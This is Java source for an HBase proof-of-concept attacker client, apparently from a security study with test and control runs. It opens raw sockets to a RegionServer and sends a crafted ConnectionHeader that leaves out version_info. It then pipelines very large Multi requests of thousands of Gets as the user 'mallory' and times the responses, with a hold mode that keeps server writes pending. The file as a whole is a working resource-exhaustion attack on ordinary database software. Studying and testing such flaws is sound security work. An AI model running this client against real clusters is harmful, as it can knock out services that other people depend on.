// B6 attacker (design §2.5): raw-socket HBase RPC client. Opens k connections to the RegionServer, sends the
// 6-byte preamble and a hand-built ConnectionHeader WITHOUT version_info (--vi none, test) or WITH
// version_info "2.6.7" (--vi 2.6.7, matched control), then, released by one barrier, m pipelined Multi calls
// per connection, each one RegionAction (atomic=false) of N Gets of row "r". Reads every response at full speed
// (parses ResponseHeader + MultiResponse, drains the cell block into a 1 MiB scratch buffer). Holds no response.
//
// Usage: java -cp "$H/lib/*:$H/lib/client-facing-thirdparty/*" B6Client --host H --port 16020
//          --region-hex <hex of region name> --n 2400 --k 1 --m 1 --vi none|2.6.7 [--user mallory]
import java.io.*;
import java.net.*;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;

import org.apache.hbase.thirdparty.com.google.protobuf.ByteString;
import org.apache.hbase.thirdparty.com.google.protobuf.CodedOutputStream;
import org.apache.hadoop.hbase.shaded.protobuf.generated.RPCProtos;
import org.apache.hadoop.hbase.shaded.protobuf.generated.HBaseProtos;
import org.apache.hadoop.hbase.shaded.protobuf.generated.ClientProtos;

public class B6Client {
  static String host = "localhost"; static int port = 16020; static String regionHex; static int n = 2400, k = 1, m = 1;
  static String vi = "none"; static String user = "mallory"; static int holdS = 0; // --hold-s: D3 diagnostic only (amendment A1)
  static final long T0 = System.currentTimeMillis();

  static synchronized void log(String s) {
    System.out.println(String.format("%d +%.3f %s", System.currentTimeMillis(), (System.currentTimeMillis() - T0) / 1000.0, s));
    System.out.flush();
  }

  static byte[] hex(String h) {
    byte[] b = new byte[h.length() / 2];
    for (int i = 0; i < b.length; i++) b[i] = (byte) Integer.parseInt(h.substring(2 * i, 2 * i + 2), 16);
    return b;
  }

  static byte[] connectionHeader() {
    RPCProtos.ConnectionHeader.Builder b = RPCProtos.ConnectionHeader.newBuilder()
      .setUserInfo(RPCProtos.UserInformation.newBuilder().setEffectiveUser(user))
      .setServiceName("ClientService")
      .setCellBlockCodecClass("org.apache.hadoop.hbase.codec.KeyValueCodec");
    if (!"none".equals(vi)) {
      b.setVersionInfo(HBaseProtos.VersionInfo.newBuilder().setVersion(vi).setUrl("b6-harness").setRevision("b6")
        .setUser("b6").setDate("2026-12-09").setSrcChecksum("b6").setVersionMajor(2).setVersionMinor(6));
    }
    return b.build().toByteArray();
  }

  static byte[] multiCall(int callId, byte[] region) throws IOException {
    RPCProtos.RequestHeader rh = RPCProtos.RequestHeader.newBuilder().setCallId(callId).setMethodName("Multi")
      .setRequestParam(true).build();
    ClientProtos.RegionAction.Builder ra = ClientProtos.RegionAction.newBuilder()
      .setRegion(HBaseProtos.RegionSpecifier.newBuilder()
        .setType(HBaseProtos.RegionSpecifier.RegionSpecifierType.REGION_NAME).setValue(ByteString.copyFrom(region)))
      .setAtomic(false);
    ClientProtos.Get get = ClientProtos.Get.newBuilder().setRow(ByteString.copyFromUtf8("r")).build();
    for (int i = 0; i < n; i++) ra.addAction(ClientProtos.Action.newBuilder().setIndex(i).setGet(get));
    ClientProtos.MultiRequest mr = ClientProtos.MultiRequest.newBuilder().addRegionAction(ra).build();
    ByteArrayOutputStream bo = new ByteArrayOutputStream();
    rh.writeDelimitedTo(bo);
    mr.writeDelimitedTo(bo);
    byte[] body = bo.toByteArray();
    ByteArrayOutputStream frame = new ByteArrayOutputStream();
    DataOutputStream d = new DataOutputStream(frame);
    d.writeInt(body.length);
    d.write(body);
    d.flush();
    return frame.toByteArray();
  }

  static void readFully(InputStream in, byte[] buf, int len) throws IOException {
    int off = 0;
    while (off < len) { int r = in.read(buf, off, len - off); if (r < 0) throw new EOFException("EOF after " + off + " of " + len); off += r; }
  }

  public static void main(String[] a) throws Exception {
    for (int i = 0; i < a.length; i += 2) {
      switch (a[i]) {
        case "--host": host = a[i + 1]; break;
        case "--port": port = Integer.parseInt(a[i + 1]); break;
        case "--region-hex": regionHex = a[i + 1]; break;
        case "--n": n = Integer.parseInt(a[i + 1]); break;
        case "--k": k = Integer.parseInt(a[i + 1]); break;
        case "--m": m = Integer.parseInt(a[i + 1]); break;
        case "--vi": vi = a[i + 1]; break;
        case "--user": user = a[i + 1]; break;
        case "--hold-s": holdS = Integer.parseInt(a[i + 1]); break;
        default: throw new IllegalArgumentException(a[i]);
      }
    }
    final byte[] region = hex(regionHex);
    final byte[] hdr = connectionHeader();
    log("start host=" + host + " port=" + port + " n=" + n + " k=" + k + " m=" + m + " vi=" + vi + " user=" + user + " holdS=" + holdS
      + " regionName=" + new String(region, "UTF-8") + " connHeaderBytes=" + hdr.length);
    final CountDownLatch ready = new CountDownLatch(k);
    final CountDownLatch go = new CountDownLatch(1);
    final AtomicLong totalResults = new AtomicLong(), totalExc = new AtomicLong(), totalCellBytes = new AtomicLong();
    final AtomicInteger okCalls = new AtomicInteger(), failedConns = new AtomicInteger();
    List<Thread> ts = new ArrayList<>();
    for (int c = 0; c < k; c++) {
      final int cid = c;
      Thread t = new Thread(() -> {
        Socket s = null;
        try {
          s = new Socket();
          s.setTcpNoDelay(true);
          s.setSoTimeout(30 * 60 * 1000);
          s.connect(new InetSocketAddress(host, port), 10000);
          DataOutputStream out = new DataOutputStream(new BufferedOutputStream(s.getOutputStream(), 1 << 16));
          InputStream in = new BufferedInputStream(s.getInputStream(), 1 << 20);
          out.write(new byte[] { 'H', 'B', 'a', 's', 0, 80 });
          out.writeInt(hdr.length);
          out.write(hdr);
          out.flush();
          byte[][] calls = new byte[m][];
          for (int j = 0; j < m; j++) calls[j] = multiCall(cid * 100 + j + 1, region);
          ready.countDown();
          go.await();
          long tSend = System.currentTimeMillis();
          for (int j = 0; j < m; j++) out.write(calls[j]);
          out.flush();
          log("conn " + cid + " sent " + m + " multi(s), request frame bytes " + calls[0].length + " each");
          byte[] scratch = new byte[1 << 20];
          DataInputStream din = new DataInputStream(in);
          for (int j = 0; j < m; j++) {
            int total = din.readInt();
            long tFirst = System.currentTimeMillis();
            RPCProtos.ResponseHeader rh = RPCProtos.ResponseHeader.parseDelimitedFrom(din);
            String what;
            int results = 0, exc = 0; Map<String, Integer> excNames = new TreeMap<>();
            if (rh.hasException()) {
              what = "EXCEPTION " + rh.getException().getExceptionClassName() + ": "
                + rh.getException().getStackTrace().split("\n")[0];
            } else {
              ClientProtos.MultiResponse mr = ClientProtos.MultiResponse.parseDelimitedFrom(din);
              for (ClientProtos.RegionActionResult rar : mr.getRegionActionResultList()) {
                if (rar.hasException()) excNames.merge("regionException:" + rar.getException().getName(), 1, Integer::sum);
                for (ClientProtos.ResultOrException roe : rar.getResultOrExceptionList()) {
                  if (roe.hasException()) { exc++; excNames.merge(roe.getException().getName(), 1, Integer::sum); }
                  else if (roe.hasResult()) results++;
                }
              }
              what = "results=" + results + " exceptions=" + exc + " " + excNames + " multiResponseBytes=" + mr.getSerializedSize();
            }
            long cb = rh.hasCellBlockMeta() ? (rh.getCellBlockMeta().getLength() & 0xffffffffL) : 0;
            long left = cb;
            if (holdS > 0 && left > 0) {   // A1: read 1 MiB of the cell block, then pause so the write stays in flight
              int r0 = (int) Math.min(scratch.length, left); readFully(din, scratch, r0); left -= r0;
              log("conn " + cid + " HOLD " + holdS + " s after " + r0 + " cell-block bytes");
              Thread.sleep(holdS * 1000L);
              log("conn " + cid + " HOLD over, draining");
            }
            while (left > 0) { int r = (int) Math.min(scratch.length, left); readFully(din, scratch, r); left -= r; }
            long tEnd = System.currentTimeMillis();
            okCalls.incrementAndGet(); totalResults.addAndGet(results); totalExc.addAndGet(exc); totalCellBytes.addAndGet(cb);
            log("conn " + cid + " call " + j + " callId=" + rh.getCallId() + " frameTotal=" + (total & 0xffffffffL)
              + " cellBlock=" + cb + " ttfb_s=" + (tFirst - tSend) / 1000.0 + " done_s=" + (tEnd - tSend) / 1000.0 + " " + what);
          }
        } catch (Throwable e) {
          failedConns.incrementAndGet();
          log("conn " + cid + " ERROR " + e);
          ready.countDown();
        } finally {
          try { if (s != null) s.close(); } catch (IOException e) { }
        }
      }, "conn-" + c);
      ts.add(t);
      t.start();
    }
    ready.await();
    log("all " + k + " connections set up; releasing barrier");
    go.countDown();
    for (Thread t : ts) t.join();
    log("END okCalls=" + okCalls + " failedConns=" + failedConns + " results=" + totalResults + " exceptions=" + totalExc
      + " cellBlockBytes=" + totalCellBytes);
  }
}
